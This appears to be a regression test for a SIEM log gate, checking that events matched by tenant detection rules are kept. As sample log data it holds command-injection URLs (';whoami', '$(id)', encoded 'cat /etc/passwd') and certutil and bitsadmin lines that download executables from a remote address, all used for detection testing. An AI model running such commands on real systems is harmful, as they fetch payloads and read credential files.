/** ExSIEM — release regression test. */
/**
 * The log gate may not discard an event an enabled detection rule matches.
 *
 * Measured 2026-11-14 by sending every attack line in the efficacy corpus
 * through the real gate: 1,065 of 1,788 were scored 0 and dropped, and 406 of
 * the 1,035 rules the ledger called PROVEN had no proving event left — a
 * `certutil -urlcache` from Sysmon, a CloudTrail PutBucketAcl, an Azure role
 * assignment. The rules were proven against parser output; the gate sits in
 * front of the engine and nothing measured the two together.
 *
 * Pinned here, against a tenant and rules of its own:
 *   1. a line the score would drop is stored when a rule of that tenant matches
 *   2. …and only then: no rule, another tenant's rule, a disabled rule → dropped
 *   3. two DIFFERENT rule-matched events with the same parsed text are both kept
 *      (the duplicate window is keyed on parsed text; every Sysmon process
 *      creation reads "Process Create")
 *   4. a rule that COUNTS events gets every one of them, repeats included
 *   5. a probe URL carrying a command is not "health-check noise"
 *   6. the shipped VMware drop rule does not discard the steps of an ESXi intrusion
 *   7. the ledger measures rules on the gated, stored row
 *   8. asking the engine costs one tenant's rules, not every tenant's: the
 *      literal prefilter is partitioned by tenant (112 tenants loaded gave each
 *      event 5,700 candidate rules and 2.1 ms; one tenant's share is 79 and 0.04 ms)
 *
 *   npx tsx --env-file=.env tests/the-gate-keeps-what-a-rule-would-fire-on.test.ts
 */
import { randomUUID } from "node:crypto";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { requireLiveDb } from "./_require-live-db";

// This file pins what the gate does when volume reduction is switched ON
// (LOG_GATE_REDUCTION=on). Off — the default — the gate's own heuristics drop
// nothing; tests/the-gate-keeps-every-accepted-log.test.ts pins that.
process.env.LOG_GATE_REDUCTION = "on";


let passed = 0, failed = 0;
function ok(cond: unknown, msg: string): void {
  if (cond) { passed++; console.log(`  ✓ ${msg}`); } else { failed++; console.log(`  ✗ FAIL: ${msg}`); }
}
const here = dirname(fileURLToPath(import.meta.url));
const src = (rel: string) => readFileSync(join(here, "..", rel), "utf8");

// ── Source-level: no database needed ─────────────────────────────────────────
console.log("\n=== the shipped gate rules and noise patterns ===");
{
  const { DEFAULT_GATE_RULES } = await import("../server/defaultGateRules");
  const ordered = [...DEFAULT_GATE_RULES].sort((a, b) => a.priority - b.priority);
  const verdict = (line: string) => ordered.find((r) => new RegExp(r.pattern, "i").test(line))?.type ?? "none";
  for (const line of [
    "hostd: SSH access has been enabled on host esxi01.corp.local by user dcui",
    "hostd: ESXi Shell has been enabled - lockdown mode disabled for host",
    "vobd: [GenericCorrelator] 3458122us: [esx.audit.ssh.enabled] SSH access has been enabled",
    "vmkernel: ESXiArgs encryptor wrote /vmfs/volumes/datastore1/vm01/vm01.vmdk.args and vm01.vmdk encrypted",
    "vmkernel: VMSA-2024-0006 exploit attempt detected against vmx process world 2098311",
  ]) ok(verdict(line) === "keep", `kept: ${line.slice(0, 70)}`);
  for (const line of [
    "vpxa: [Originator@6876 sub=vpxLro] Task vim.VirtualMachine.migrate completed",
    "vmkernel: cpu12:2098311)NetPort: 1810: enabled port 0x4000012 with mac 00:50:56:aa:bb:cc",
    "hostd: Hostsvc.NetworkProvider: DVPort 12 heartbeat status changed",
  ]) ok(verdict(line) === "drop", `still dropped as operational noise: ${line.slice(0, 60)}`);

  const gate = src("server/logGate.ts");
  const noise = /const NOISE_PATTERNS: RegExp\[\] = \[([\s\S]*?)\n\];/.exec(gate)?.[1] ?? "";
  const probe = noise.split("\n").map((l) => l.trim()).find((l) => l.startsWith("/(?:GET|HEAD)")) ?? "";
  const re = new RegExp(probe.slice(1, probe.lastIndexOf("/")), "i");
  ok(re.test("GET /healthz HTTP/1.1") && re.test("GET /ping?probe=1 HTTP/1.1") && re.test("HEAD /status/live HTTP/2"), "plain probe URLs are still noise");
  ok(!re.test("GET /ping?host=127.0.0.1;whoami HTTP/1.1") && !re.test("GET /health?x=$(id) HTTP/1.1") && !re.test("GET /status?q=%3Bcat%20/etc/passwd HTTP/1.1"),
    "a probe URL carrying shell metacharacters or encoding is not noise");
  ok(/LOG_GATE_KEEP_RULE_MATCHES/.test(gate) && /LOG_GATE_KEEP_RULE_MATCHES/.test(src("docs/CONFIGURATION.md")) && /LOG_GATE_KEEP_RULE_MATCHES/.test(src(".env.example")),
    "the switch is LOG_GATE_KEEP_RULE_MATCHES, and it is documented");
  const ledger = src("tools/rule-verification-ledger.mjs");
  ok(/G\.gateLog\(s\.line/.test(ledger) && /g\.action !== "store"/.test(ledger) && /gateDropped/.test(ledger),
    "the rule ledger sends each attack line through the gate and lists what it drops");
}

console.log("\n=== 8. the literal prefilter is partitioned ===");
{
  const { LiteralPrefilter } = await import("../server/lib/literalPrefilter");
  const pf = new LiteralPrefilter<string>();
  for (let t = 0; t < 100; t++) pf.add("mimikatz", `rule-of-tenant-${t}`, `tenant-${t}`);
  pf.add("mimikatz", "inherited", "tenant-7");
  pf.build();
  const one = new Set<string>(); pf.collect("ran mimikatz.exe", one, "tenant-7");
  ok(one.size === 2 && one.has("rule-of-tenant-7") && one.has("inherited"), `an event is offered its own partition's items only  [${one.size} of 101]`);
  const none = new Set<string>(); pf.collect("ran mimikatz.exe", none, "tenant-unknown");
  ok(none.size === 0, "a partition with nothing registered gets nothing");
  const all = new Set<string>(); pf.collect("ran mimikatz.exe", all);
  ok(all.size === 101, "with no partition named, every item is still returned");
}

if (!requireLiveDb("the gate / rule-engine agreement")) {
  console.log(`\n${passed} passed, ${failed} failed (database part skipped)`);
  process.exit(failed ? 1 : 0);
}

const { db } = await import("../server/db");
const { sql } = await import("drizzle-orm");
const rp = await import("../server/realtimePipeline");
const G = await import("../server/logGate");

const T = `gk-${randomUUID().slice(0, 8)}`, OTHER = `gk-${randomUUID().slice(0, 8)}`;
const mk = async (tenant: string, name: string, needle: string, threshold = 1) => {
  const r: any = await db.execute(sql`
    INSERT INTO correlation_rules (tenant_id, name, rule_type, conditions, rule_logic, output_severity, is_enabled)
    VALUES (${tenant}, ${name}, ${threshold > 1 ? "threshold" : "pattern_match"},
            ${JSON.stringify([{ field: "message", operator: "contains", value: needle }])}::jsonb,
            ${JSON.stringify({ threshold })}::jsonb, 'medium', true) RETURNING id`);
  return String((r.rows ?? r)[0].id);
};
try {
  for (const t of [T, OTHER]) await db.execute(sql`INSERT INTO tenants (id, name, contact_email) VALUES (${t}, ${t}, ${t + "@test.invalid"})`);
  const single = await mk(T, "gk single", "zqmarkersingle");
  await mk(T, "gk counted", "zqmarkercount", 3);
  await mk(OTHER, "gk other tenant", "zqmarkerother");
  const sharedMine = await mk(T, "gk shared literal", "zqmarkershared");
  const sharedTheirs = await mk(OTHER, "gk shared literal", "zqmarkershared");
  await rp._refreshCorrelationRulesForTests();
  G.invalidateTenantRuleCache(T);

  const line = (body: string, n = 1) => `Jul  2 10:00:0${n} appsrv01 batchd[311]: ${body}`;
  const gate = (body: string, tenant = T, n = 1, host = "appsrv01") => G.gateLog(line(body, n), host, "info", "syslog", tenant);

  console.log("\n=== 1–2. a rule keeps what the score would drop, and only a rule ===");
  const before = G.getGateStats().keptByRule;
  const plain = await gate("worker finished batch 12 in 340ms");
  ok(plain.action === "drop" && /^low-score/.test(plain.reason), `control: the same shape of line with no rule interest is dropped  [${plain.reason}]`);
  const kept = await gate("worker finished batch 13 zqmarkersingle in 340ms");
  ok(kept.action === "store" && /^rule-match/.test(kept.reason), `a line a rule matches is stored, and says why  [${kept.reason}]`);
  ok(G.getGateStats().keptByRule === before + 1, "…and is counted as kept by a rule");
  const foreign = await gate("worker finished batch 14 zqmarkerother in 340ms");
  ok(foreign.action === "drop", `another tenant's rule keeps nothing here  [${foreign.reason}]`);
  const theirs = await gate("worker finished batch 14 zqmarkerother in 340ms", OTHER);
  ok(theirs.action === "store", "…and does keep it in its own tenant");

  console.log("\n=== 8b. candidates are this tenant's rules ===");
  {
    const cands = rp._prefilterCandidateIds({ tenantId: T, source: "h", level: "info", category: "syslog", message: "x zqmarkershared y", rawPayload: {} } as any);
    ok(cands.has(sharedMine) && !cands.has(sharedTheirs), "the same literal in two tenants: the event's candidates hold its own tenant's rule, not the other's");
  }

  console.log("\n=== 8c. one compiled regex per pattern, however many tenants hold the rule ===");
  {
    // With 100 tenants loaded, each tenant's copy of a shipped rule compiled its
    // own RegExp for the same text: matching cost 950 µs per event against 357,
    // and a refresh 12 s against 3.5 with this and the literal-set memo.
    const rx = async (tenant: string) => {
      const r: any = await db.execute(sql`
        INSERT INTO correlation_rules (tenant_id, name, rule_type, conditions, rule_logic, output_severity, is_enabled)
        VALUES (${tenant}, 'gk shared regex', 'pattern_match',
                ${JSON.stringify([{ field: "message", operator: "regex", value: "(?i)zqmarkerregex[0-9]{2,4}\\b" }])}::jsonb, '{"threshold":1}'::jsonb, 'low', true) RETURNING id`);
      return String((r.rows ?? r)[0].id);
    };
    const a = await rx(T), b = await rx(OTHER);
    await rp._refreshCorrelationRulesForTests();
    const ra = rp._compiledRuleForTests(a)?.conditions[0]?.regex, rb = rp._compiledRuleForTests(b)?.conditions[0]?.regex;
    ok(ra instanceof RegExp && ra === rb, "the same pattern in two tenants' rules is one RegExp object");
    ok(rp.safeRegex("(a+)+$") === undefined && rp.safeRegex("(a+)+$") === undefined, "a pattern the safety gate refuses stays refused when asked again");
    const g1 = await G.gateLog("Jul  2 10:00:09 appsrv03 batchd[1]: tick zqmarkerregex123 done", "appsrv03", "info", "syslog", T);
    const g2 = await G.gateLog("Jul  2 10:00:09 appsrv03 batchd[1]: tick zqmarkerregex123 done", "appsrv03", "info", "syslog", OTHER);
    ok(g1.action === "store" && g2.action === "store", "…and it still matches for each tenant");
  }

  console.log("\n=== 3. two different rule-matched events are two events ===");
  const again = await gate("worker finished batch 13 zqmarkersingle in 340ms");
  ok(again.action === "drop" && again.reason === "duplicate", `the identical record again is still a duplicate  [${again.reason}]`);
  // Same parsed message, different record — the precomputed (syslog worker) path,
  // where the parsed text is what the worker hands over.
  const sync = (raw: string, score = 0) => G.gateLogSync({
    raw, source: "ws01", isNoise: false, parsedOk: true, parsedMessage: "Process Create zqmarkersingle",
    parsedFields: { hostname: "ws01" }, parserUsed: "sysmon", effectiveLevel: "info", effectiveCategory: "sysmon", score,
  }, T, []);
  const a = sync('{"EventID":1,"CommandLine":"certutil -urlcache -f http://203.0.113.7/a.exe"}');
  const b = sync('{"EventID":1,"CommandLine":"bitsadmin /transfer j http://203.0.113.7/b.exe"}');
  const b2 = sync('{"EventID":1,"CommandLine":"bitsadmin /transfer j http://203.0.113.7/b.exe"}');
  ok(a.action === "store" && b.action === "store", `same parsed text, different record: both stored  [${a.reason} / ${b.reason}]`);
  ok(b2.action === "drop" && b2.reason === "duplicate", "…and the same record a second time is not");
  const noRule = (raw: string) => G.gateLogSync({
    raw, source: "ws02", isNoise: false, parsedOk: true, parsedMessage: "Process Create", parsedFields: { hostname: "ws02" },
    parserUsed: "sysmon", effectiveLevel: "info", effectiveCategory: "sysmon", score: 0 }, T, []);
  ok(noRule('{"EventID":1,"CommandLine":"notepad.exe"}').action === "drop", "the precomputed path still drops a low-score line no rule wants");

  console.log("\n=== 4. a rule that counts gets every event ===");
  const counted = [await gate("retry zqmarkercount", T, 2), await gate("retry zqmarkercount", T, 2), await gate("retry zqmarkercount", T, 2)];
  ok(counted.every((c) => c.action === "store"), `three identical events a threshold rule counts: all stored  [${counted.map((c) => c.reason).join(", ")}]`);

  console.log("\n=== 2b. a disabled rule keeps nothing ===");
  await db.execute(sql`UPDATE correlation_rules SET is_enabled = false, updated_at = NOW() WHERE id = ${single}`);
  await rp._refreshCorrelationRulesForTests();
  const off = await gate("worker finished batch 15 zqmarkersingle in 340ms", T, 3, "appsrv02");
  ok(off.action === "drop" && /^low-score/.test(off.reason), `rule switched off → the score decides again  [${off.reason}]`);
} finally {
  await db.execute(sql`DELETE FROM correlation_rules WHERE tenant_id IN (${T}, ${OTHER})`);
  await db.execute(sql`DELETE FROM tenants WHERE id IN (${T}, ${OTHER})`);
}

console.log(`\n${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
